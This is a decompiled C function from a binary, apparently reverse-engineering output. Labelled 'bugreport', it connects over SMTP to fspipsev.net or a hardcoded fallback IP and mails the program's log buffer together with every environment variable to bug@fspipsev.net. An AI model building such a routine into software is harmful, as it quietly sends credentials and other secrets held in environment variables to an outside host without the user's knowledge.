/* FUNCTION bugreport @ 08055eef */

undefined4 bugreport(void)

{
  char cVar1;
  int iVar2;
  ssize_t sVar3;
  uint uVar4;
  int iVar5;
  undefined1 *puVar6;
  byte *pbVar7;
  undefined1 *puVar8;
  char *pcVar9;
  byte *pbVar10;
  bool bVar11;
  bool bVar12;
  undefined4 local_30;
  undefined2 local_28;
  uint16_t local_26;
  in_addr aiStack_24 [3];
  int local_18;
  uint local_14;
  int local_10;
  
  local_10 = 0;
  iVar2 = gethostaddr("fspipsev.net",&local_28,0x10);
  if (iVar2 < 0) {
    local_28 = 2;
    inet_aton("61.141.247.7",aiStack_24);
  }
  local_26 = htons(0x19);
  local_18 = tcp_connect(0xffffffff,&local_28,0x10);
  if (local_18 < 0) {
    fprintf(stderr,"bugreport: E%.03d cannot connect to server!\n",0x4c);
    local_30 = 0xffffffff;
  }
  else {
    local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x50);
    bVar11 = false;
    bVar12 = local_14 == 0;
    if ((int)local_14 < 0) {
      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x51);
      local_30 = 0xffffffff;
    }
    else {
      (&bugrpbuf)[local_14] = 0;
      iVar2 = 3;
      pbVar7 = &bugrpbuf;
      pbVar10 = &DAT_0805f491;
      do {
        if (iVar2 == 0) break;
        iVar2 = iVar2 + -1;
        bVar11 = *pbVar7 < *pbVar10;
        bVar12 = *pbVar7 == *pbVar10;
        pbVar7 = pbVar7 + 1;
        pbVar10 = pbVar10 + 1;
      } while (bVar12);
      if ((!bVar11 && !bVar12) == bVar11) {
        sVar3 = write(local_18,"HELO fspipsev.net\r\n",0x13);
        if (sVar3 < 0) {
          fprintf(stderr,"bugreport: E%.03d: connection error\n",0x5d);
          local_30 = 0xffffffff;
        }
        else {
          local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x61);
          bVar11 = false;
          bVar12 = local_14 == 0;
          if ((int)local_14 < 0) {
            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x62);
            local_30 = 0xffffffff;
          }
          else {
            (&bugrpbuf)[local_14] = 0;
            iVar2 = 3;
            pbVar7 = &bugrpbuf;
            pbVar10 = &DAT_0805f4d1;
            do {
              if (iVar2 == 0) break;
              iVar2 = iVar2 + -1;
              bVar11 = *pbVar7 < *pbVar10;
              bVar12 = *pbVar7 == *pbVar10;
              pbVar7 = pbVar7 + 1;
              pbVar10 = pbVar10 + 1;
            } while (bVar12);
            if ((!bVar11 && !bVar12) == bVar11) {
              sVar3 = write(local_18,"MAIL FROM:<bug@fspipsev.net>\r\n",0x1e);
              if (sVar3 < 0) {
                fprintf(stderr,"bugreport: E%.03d: connection error\n",0x6e);
                local_30 = 0xffffffff;
              }
              else {
                local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x72);
                bVar11 = false;
                bVar12 = local_14 == 0;
                if ((int)local_14 < 0) {
                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0x73);
                  local_30 = 0xffffffff;
                }
                else {
                  (&bugrpbuf)[local_14] = 0;
                  iVar2 = 3;
                  pbVar7 = &bugrpbuf;
                  pbVar10 = &DAT_0805f4d1;
                  do {
                    if (iVar2 == 0) break;
                    iVar2 = iVar2 + -1;
                    bVar11 = *pbVar7 < *pbVar10;
                    bVar12 = *pbVar7 == *pbVar10;
                    pbVar7 = pbVar7 + 1;
                    pbVar10 = pbVar10 + 1;
                  } while (bVar12);
                  if ((!bVar11 && !bVar12) == bVar11) {
                    sVar3 = write(local_18,"RCPT TO:<bug@fspipsev.net>\r\n",0x1c);
                    if (sVar3 < 0) {
                      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x7f);
                      local_30 = 0xffffffff;
                    }
                    else {
                      local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x83);
                      bVar11 = false;
                      bVar12 = local_14 == 0;
                      if ((int)local_14 < 0) {
                        fprintf(stderr,"bugreport: E%.03d: connection error\n",0x84);
                        local_30 = 0xffffffff;
                      }
                      else {
                        (&bugrpbuf)[local_14] = 0;
                        iVar2 = 3;
                        pbVar7 = &bugrpbuf;
                        pbVar10 = &DAT_0805f4d1;
                        do {
                          if (iVar2 == 0) break;
                          iVar2 = iVar2 + -1;
                          bVar11 = *pbVar7 < *pbVar10;
                          bVar12 = *pbVar7 == *pbVar10;
                          pbVar7 = pbVar7 + 1;
                          pbVar10 = pbVar10 + 1;
                        } while (bVar12);
                        if ((!bVar11 && !bVar12) == bVar11) {
                          sVar3 = write(local_18,"DATA\r\n",6);
                          if (sVar3 < 0) {
                            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x90);
                            local_30 = 0xffffffff;
                          }
                          else {
                            local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x94);
                            bVar11 = false;
                            bVar12 = local_14 == 0;
                            if ((int)local_14 < 0) {
                              fprintf(stderr,"bugreport: E%.03d: connection error\n",0x95);
                              local_30 = 0xffffffff;
                            }
                            else {
                              (&bugrpbuf)[local_14] = 0;
                              iVar2 = 3;
                              pbVar7 = &bugrpbuf;
                              pbVar10 = &DAT_0805f51b;
                              do {
                                if (iVar2 == 0) break;
                                iVar2 = iVar2 + -1;
                                bVar11 = *pbVar7 < *pbVar10;
                                bVar12 = *pbVar7 == *pbVar10;
                                pbVar7 = pbVar7 + 1;
                                pbVar10 = pbVar10 + 1;
                              } while (bVar12);
                              if ((!bVar11 && !bVar12) == bVar11) {
                                if (logbuf_tail < 0x1001) {
                                  puVar6 = &logbuf;
                                  puVar8 = &bugrpbuf;
                                  for (uVar4 = logbuf_tail; uVar4 != 0; uVar4 = uVar4 - 1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  local_14 = logbuf_tail;
                                }
                                else {
                                  logbuf_tail = logbuf_tail - 0x1000;
                                  uVar4 = ~logbuf_tail;
                                  iVar5 = (uVar4 & 0xfff) + 1;
                                  puVar6 = &logbuf + (logbuf_tail & 0xfff);
                                  puVar8 = &bugrpbuf;
                                  for (iVar2 = iVar5; iVar2 != 0; iVar2 = iVar2 + -1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  puVar6 = &logbuf;
                                  puVar8 = &DAT_08062761 + (uVar4 & 0xfff);
                                  for (iVar5 = 0x1000 - iVar5; iVar5 != 0; iVar5 = iVar5 + -1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  local_14 = 0x1000;
                                }
                                (&bugrpbuf)[local_14] = 10;
                                (&DAT_08062761)[local_14] = 10;
                                local_14 = local_14 + 2;
                                for (; *(int *)(local_10 * 4 + environ) != 0;
                                    local_10 = local_10 + 1) {
                                  uVar4 = 0xffffffff;
                                  pcVar9 = *(char **)(local_10 * 4 + environ);
                                  do {
                                    if (uVar4 == 0) break;
                                    uVar4 = uVar4 - 1;
                                    cVar1 = *pcVar9;
                                    pcVar9 = pcVar9 + 1;
                                  } while (cVar1 != '\0');
                                  uVar4 = ~uVar4;
                                  puVar6 = *(undefined1 **)(local_10 * 4 + environ);
                                  puVar8 = &bugrpbuf + local_14;
                                  while (uVar4 = uVar4 - 1, uVar4 != 0) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  uVar4 = 0xffffffff;
                                  pcVar9 = *(char **)(local_10 * 4 + environ);
                                  do {
                                    if (uVar4 == 0) break;
                                    uVar4 = uVar4 - 1;
                                    cVar1 = *pcVar9;
                                    pcVar9 = pcVar9 + 1;
                                  } while (cVar1 != '\0');
                                  iVar2 = (~uVar4 - 1) + local_14;
                                  (&bugrpbuf)[iVar2] = 10;
                                  local_14 = iVar2 + 1;
                                }
                                (&bugrpbuf)[local_14] = 10;
                                (&DAT_08062761)[local_14] = 10;
                                *(undefined2 *)(&DAT_08062762 + local_14) = 0xd2e;
                                *(undefined1 *)(local_14 + 0x8062764) = 10;
                                local_14 = local_14 + 5;
                                fwrite(&bugrpbuf,local_14,1,stderr);
                                sVar3 = write(local_18,&bugrpbuf,local_14);
                                if (sVar3 < 0) {
                                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0xbd);
                                  local_30 = 0xffffffff;
                                }
                                else {
                                  local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0xc1);
                                  bVar11 = false;
                                  bVar12 = local_14 == 0;
                                  if ((int)local_14 < 0) {
                                    fprintf(stderr,"bugreport: E%.03d: connection error\n",0xc2);
                                    local_30 = 0xffffffff;
                                  }
                                  else {
                                    (&bugrpbuf)[local_14] = 0;
                                    iVar2 = 3;
                                    pbVar7 = &bugrpbuf;
                                    pbVar10 = &DAT_0805f4d1;
                                    do {
                                      if (iVar2 == 0) break;
                                      iVar2 = iVar2 + -1;
                                      bVar11 = *pbVar7 < *pbVar10;
                                      bVar12 = *pbVar7 == *pbVar10;
                                      pbVar7 = pbVar7 + 1;
                                      pbVar10 = pbVar10 + 1;
                                    } while (bVar12);
                                    if ((!bVar11 && !bVar12) == bVar11) {
                                      write(local_18,"QUIT\r\n",7);
                                      _tcp_gets(local_18,&bugrpbuf,0x1fff,0xcd);
                                      close(local_18);
                                      local_30 = 0;
                                    }
                                    else {
                                      fprintf(stderr,"bugreport: E%.03d: server error: %s\n",200,
                                              &bugrpbuf);
                                      local_30 = 0xffffffff;
                                    }
                                  }
                                }
                              }
                              else {
                                fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x9b,
                                        &bugrpbuf);
                                local_30 = 0xffffffff;
                              }
                            }
                          }
                        }
                        else {
                          fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x8a,&bugrpbuf);
                          local_30 = 0xffffffff;
                        }
                      }
                    }
                  }
                  else {
                    fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x79,&bugrpbuf);
                    local_30 = 0xffffffff;
                  }
                }
              }
            }
            else {
              fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x68,&bugrpbuf);
              local_30 = 0xffffffff;
            }
          }
        }
      }
      else {
        fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x57,&bugrpbuf);
        local_30 = 0xffffffff;
      }
    }
  }
  return local_30;
}



